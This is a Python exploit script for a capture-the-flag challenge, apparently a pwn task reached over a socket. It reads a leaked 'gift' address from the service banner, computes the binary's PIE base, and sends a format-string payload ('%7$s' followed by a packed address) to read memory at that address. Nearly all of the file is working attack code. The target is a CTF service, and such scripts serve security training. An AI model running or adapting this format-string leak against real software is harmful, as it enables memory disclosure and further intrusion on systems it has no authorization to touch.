#!/usr/bin/env python3
import socket
import re
import struct
import time

HOST = "challs.scriptsorcerers.xyz"
PORT = 10391

MARK = b"END!"

def p64(x):
    return struct.pack("<Q", x)

def recv_until(sock, token=b"Enter input: ", timeout=3):
    sock.settimeout(timeout)
    data = b""
    try:
        while token not in data:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk
    except Exception:
        pass
    return data

def query(payload):
    s = socket.create_connection((HOST, PORT), timeout=5)
    banner = recv_until(s)

    m = re.search(rb"stdin\): (0x[0-9a-fA-F]+)", banner)
    gift = int(m.group(1), 16)

    s.sendall(payload + b"\n")
    time.sleep(0.15)

    out = recv_until(s)
    s.close()
    out = out.replace(b"Enter input: ", b"")
    return gift, out

def unpack_leak(bs):
    # %s stops at NUL, so pad back to 8 bytes.
    bs = bs[:8].ljust(8, b"\x00")
    return struct.unpack("<Q", bs)[0]

gift, _ = query(b"A")
base = gift - 0x4030

print(f"[+] gift address = {hex(gift)}")
print(f"[+] PIE base     = {hex(base)}")

# len("%7$sEND!") == 8, so p64(gift) is argument 7.
payload = b"%7$s" + MARK + p64(gift)
gift2, out = query(payload)

leak = out.split(MARK, 1)[0]
val = unpack_leak(leak)

print(f"[+] raw bytes at gift: {leak!r}")
print(f"[+] *(gift) guessed : {hex(val)}")